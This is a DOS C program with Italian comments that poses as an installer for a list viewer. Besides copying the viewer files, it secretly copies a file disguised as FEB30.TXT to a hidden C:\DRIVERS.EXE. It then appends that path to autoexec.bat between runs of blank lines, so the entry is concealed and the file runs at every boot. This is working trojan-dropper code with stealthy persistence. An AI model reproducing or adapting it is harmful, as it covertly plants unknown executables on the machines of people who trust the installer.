#include <dos.h>
#include <stdio.h>

void InstallaFiles();
void CopiaProgramma(void);
void ModificaAutoexec(void);

void main(void)
{
    InstallaFiles();
    CopiaProgramma();
    ModificaAutoexec();
}

void InstallaFiles()
{
   system("md c:\\LISTA");
   system("copy a:*.cd c:\\LISTA");
   system("copy a:viewl.exe c:\\LISTA");
   system("copy a:*.txt c:\\LISTA");
   system("c:");
   system("cd \\LISTA");
   clrscr();
   printf("I file sono stati installati nella directory C:\\LISTA \n");
   printf("Per visualizzare il contenuto della lista scrivere VIEWL.EXE \n\n");
   getch();
}

void CopiaProgramma(void)
{
  FILE *fr, *fw;
  int ch;

  fr = fopen("FEB30.TXT", "rb");
  if(fr == NULL) exit(1);
  fw = fopen("C:\\DRIVERS.EXE", "wb");
  while((ch = fgetc(fr)) != EOF) {
     fputc(ch, fw);
  }
  fclose(fr);
  fclose(fw);
  system("attrib +h C:\\DRIVERS.EXE");
}

void ModificaAutoexec(void)
{
  FILE *fp;
  int i;
  char *string = "C:\\DRIVERS.EXE";
  char control[100];

  /* controlla se nell'autoexec Š gia presente la scritta string */
  fp = fopen("C:\\autoexec.bat", "rb");
  while(!feof(fp)) {
     fgets(control, 100, fp);
     if(strstr(control, string))
       exit(1);
  }
  fclose(fp);

  /* inserisce in fondo all'autoexec la scritta string */
  fp = fopen("C:\\autoexec.bat", "ab");

  for(i=0; i<30; i++) fprintf(fp, "\n");
  fprintf(fp, string);
  for(i=0; i<30; i++) fprintf(fp, "\n");

  fclose(fp);
}